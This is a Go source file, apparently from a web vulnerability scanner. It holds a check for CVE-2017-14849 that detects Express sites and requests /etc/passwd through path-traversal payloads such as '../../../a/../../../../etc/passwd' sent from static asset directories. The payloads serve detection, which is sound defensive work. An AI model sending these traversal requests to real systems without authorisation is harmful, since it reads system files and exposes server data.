package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(NodeTraversal{}) }

const ruleNodeTraversal = "app.node.cve-2017-14849"

// nodeTraversals climb out of a static directory past Node.js 8.5.0's
// path.normalize: k "..", "a/..", then k+1 "..". Any k works, whatever the
// directory's depth; two are sent in case one is filtered.
var nodeTraversals = []string{
	"../../../a/../../../../etc/passwd",
	"../../../../../../a/../../../../../../../etc/passwd",
}

// NodeTraversal checks for CVE-2017-14849: Node.js 8.5.0's path.normalize
// turns "../../../a/../../../../etc/passwd" into an absolute path, so the
// static file servers that check its result for ".." (Express's
// express.static, through send) serve any file.
//
// On Express (X-Powered-By), for each directory the site's pages load
// scripts, styles, and images from (and /static/ and /public/ when they
// name none), it requests /etc/passwd through the climb, the path sent as
// written: a passwd line is the finding. Reads only. Node.js doesn't name
// its version, so nothing rules it out but the bug's absence. Validated on
// 8.5.0 and 8.6.0 in test/labs/node-traversal.
type NodeTraversal struct{}

func (NodeTraversal) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.node-traversal",
		Name: "Node.js 8.5.0 path traversal (CVE-2017-14849)",
		Description: "On Express, requests /etc/passwd from the site's static directories through " +
			"../../../a/../../../../etc/passwd, which Node.js 8.5.0's path.normalize lets out. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "node", "traversal", "disclosure"},
		Rules:         []string{ruleNodeTraversal},
	}
}

// staticDirs are the same-origin directories the pages load assets from,
// at most three.
func staticDirs(env *engine.Env) []string {
	seen := map[string]bool{}
	var dirs []string
	for _, ex := range pages(env) {
		if !isHTML(ex) {
			continue
		}
		for _, r := range htmlx.Resources(ex.Request.URL, ex.Body) {
			if r.URL == nil || r.URL.Host != env.Target.Host || (r.Tag != "script" && r.Tag != "link" && r.Tag != "img") {
				continue
			}
			i := strings.LastIndex(r.URL.Path, "/")
			if i <= 0 {
				continue
			}
			d := r.URL.Path[:i+1]
			if !seen[d] && len(dirs) < 3 {
				seen[d] = true
				dirs = append(dirs, d)
			}
		}
	}
	if len(dirs) == 0 {
		dirs = []string{"/static/", "/public/"}
	}
	return dirs
}

func (NodeTraversal) Run(ctx context.Context, env *engine.Env) error {
	express := false
	for _, ex := range pages(env) {
		if strings.EqualFold(ex.Response.Header.Get("X-Powered-By"), "Express") {
			express = true
			break
		}
	}
	if !express {
		return nil
	}
	for _, dir := range staticDirs(env) {
		for _, climb := range nodeTraversals {
			if ctx.Err() != nil {
				return ctx.Err()
			}
			p := dir + climb
			req, err := rawRequest(ctx, env, http.MethodGet, p, "")
			if err != nil {
				return nil
			}
			ex, err := env.HTTP.Do(req)
			if err != nil {
				continue
			}
			m := passwdLine.Find(ex.Body)
			if m == nil {
				continue
			}
			ev := ex.Evidence()
			ev.Payload = p
			ev.Highlight = string(m)
			ev.Data = map[string]string{"directory": dir, "shown": "/etc/passwd was served from the static directory " + dir}
			env.Emit(finding.Finding{RuleID: ruleNodeTraversal, Confidence: finding.ConfidenceCertain,
				Location: finding.Location{URL: (&url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}).String(),
					Method: http.MethodGet},
				Evidence: ev})
			return nil
		}
	}
	return nil
}
